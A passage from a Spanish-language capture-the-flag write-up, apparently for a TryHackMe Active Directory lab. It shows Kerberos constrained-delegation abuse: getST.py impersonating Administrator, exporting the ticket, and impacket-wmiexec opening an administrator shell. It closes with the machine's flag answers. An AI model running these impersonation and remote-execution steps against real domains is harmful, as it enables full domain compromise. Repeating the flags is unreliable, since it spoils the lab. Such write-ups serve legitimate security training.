msDS-AllowedToDelegateTo: oakley/DC/COOCTUS
```

Utilizamos la herramienta **getST.py** para impersonar al usuario **Administrator** y obtener un ticket Kerberos válido.

```bash
python3 /usr/share/doc/python3-impacket/examples/getST.py -spn oakley/DC.COOCTUS.CORP -impersonate Administrator "COOCTUS.CORP/password-reset:resetpassword" -dc-ip 10.65.146.94 
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@oakley_DC.COOCTUS.CORP@COOCTUS.CORP.ccache
```

Una vez obtenido el ticket Kerberos, lo exportamos en la variable de entorno **KRB5CCNAME**, lo que permite que las herramientas compatibles con Kerberos usen ese ticket para autenticarse sin necesidad de credenciales adicionales.

```bash
export KRB5CCNAME=Administrator@oakley_DC.COOCTUS.CORP@COOCTUS.CORP.ccache
```

Utilizamos **klist** para confirmar que el ticket Kerberos se exportó correctamente.

```bash
klist

Ticket cache: FILE:Administrator@oakley_DC.COOCTUS.CORP@COOCTUS.CORP.ccache
Default principal: Administrator@COOCTUS.CORP

Valid starting     Expires            Service principal
12/12/25 20:10:59  13/12/25 06:10:58  oakley/DC.COOCTUS.CORP@COOCTUS.CORP
	renew until 13/12/25 20:10:53
```

### **Acceso al sistema usando Kerberos**

Finalmente, utilizamos la herramienta **impacket-wmiexec** para autenticarnos en el sistema usando el ticket Kerberos obtenido previamente, logrando acceso remoto con privilegios de administrador sin necesidad de proporcionar credenciales adicionales.

```bash
 impacket-wmiexec -k DC.COOCTUS.CORP
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>whoami
cooctus\administrator
```

### **Obteniendo las flags**

Una vez obtenido el acceso al sistema con privilegios de administrador, procedimos a localizar y recuperar las flags faltantes, completando el compromiso total de la máquina.

**FLAGS**

```bash
C:\shares\Home>type priv-esc-2.txt
THM{Wh4t-t0-d0...Wh4t-t0-d0}
C:\shares\Home>type priv-esc.txt
THM{0n-Y0ur-Way-t0-DA}
C:\shares\Home>type user.txt
THM{Gu3st_Pl3as3}
```

**FLAG DE ROOT**

```bash
C:\Perflogs\Admin>type root.txt
THM{Cr0ccCrewStr1kes!}
```

### Conclusión

Esta máquina muestra cómo una mala configuración de SPNs y de la delegación de Kerberos puede llevar al compromiso total de un dominio.
